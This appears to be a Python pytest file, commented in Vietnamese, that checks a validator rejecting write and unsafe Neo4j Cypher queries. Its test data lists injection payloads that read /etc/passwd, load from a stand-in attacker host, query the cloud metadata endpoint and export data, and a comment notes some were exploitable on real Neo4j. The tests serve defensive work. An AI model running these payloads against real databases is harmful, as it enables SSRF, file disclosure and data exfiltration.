import pytest

from src.features.knowledge_graph.domain.entities.cypher_query import CypherQuery
from src.features.knowledge_graph.domain.exceptions import GraphQueryError


def test_accepts_plain_read_query():
    query = CypherQuery(text="MATCH (n) RETURN n")

    assert query.text == "MATCH (n) RETURN n"


def test_is_frozen_so_a_validated_query_cannot_be_mutated_afterwards():
    query = CypherQuery(text="MATCH (n) RETURN n")

    with pytest.raises(Exception):
        query.text = "DELETE (n)"


def test_two_queries_with_same_text_are_equal():
    assert CypherQuery(text="MATCH (n) RETURN n") == CypherQuery(text="MATCH (n) RETURN n")


@pytest.mark.parametrize("keyword", ["CREATE", "MERGE", "DELETE", "SET", "REMOVE", "DROP"])
def test_rejects_write_keywords(keyword):
    with pytest.raises(GraphQueryError) as exc_info:
        CypherQuery(text=f"{keyword} (n:Test) RETURN n")

    assert keyword in str(exc_info.value)


@pytest.mark.parametrize("keyword", ["create", "Merge", "dElEtE"])
def test_rejects_write_keywords_regardless_of_case(keyword):
    with pytest.raises(GraphQueryError):
        CypherQuery(text=f"{keyword} (n:Test) RETURN n")


@pytest.mark.parametrize(
    "cypher",
    [
        "CALL apoc.refactor.mergeNodes([n1, n2]) YIELD node RETURN node",
        "CALL apoc.periodic.iterate('MATCH (n) RETURN n', 'DETACH DELETE n', {}) YIELD batches RETURN batches",
        "LOAD CSV FROM 'file:///etc/passwd' AS row RETURN row",
        "LOAD CSV WITH HEADERS FROM 'https://evil.example.com/x.csv' AS row RETURN row",
        # Hai payload dưới đây đã được kiểm chứng là KHAI THÁC ĐƯỢC trên Neo4j thật
        # trước khi namespace APOC bị chặn toàn bộ.
        "CALL apoc.load.jsonParams('http://169.254.169.254/latest/meta-data/', {}, null) YIELD value RETURN value",
        "CALL apoc.export.csv.all('exfil.csv', {}) YIELD file RETURN file",
        "CALL apoc.load.xml('file:///etc/passwd') YIELD value RETURN value",
        "CALL db.createLabel('Injected')",
        "CALL dbms.listConfig() YIELD name RETURN name",
    ],
)
def test_rejects_apoc_write_procedures_and_load_csv(cypher):
    """APOC write procedure có dấu chấm và `LOAD CSV` là hai từ, nên không
    khớp khuôn `\\b{kw}\\b` — cần pattern riêng. `LOAD CSV` cho phép đọc file
    hoặc URL bất kỳ từ trong container Neo4j (vector SSRF / đọc file cục bộ)
    dù bản thân là câu lệnh chỉ-đọc. Hai APOC payload đầu tiên đã được kiểm
    chứng là exploit được trên Neo4j thực tế."""
    with pytest.raises(GraphQueryError):
        CypherQuery(text=cypher)


def test_does_not_reject_read_query_that_merely_contains_keyword_as_substring():
    """`\\b` word boundary phải ngăn false positive — `SETTINGS` không phải `SET`."""
    query = CypherQuery(text="MATCH (n:SETTINGS) RETURN n.createdBy")

    assert query.text.startswith("MATCH")


def test_rejects_write_keyword_hidden_after_a_newline():
    with pytest.raises(GraphQueryError):
        CypherQuery(text="MATCH (n)\nDETACH DELETE n")


def test_does_not_reject_node_property_whose_name_contains_db():
    """Chặn `db.` phải neo vào `CALL` để không chặn oan thuộc tính node hợp lệ."""
    query = CypherQuery(text="MATCH (n) RETURN n.db_version, n.dbname")

    assert query.text.startswith("MATCH")
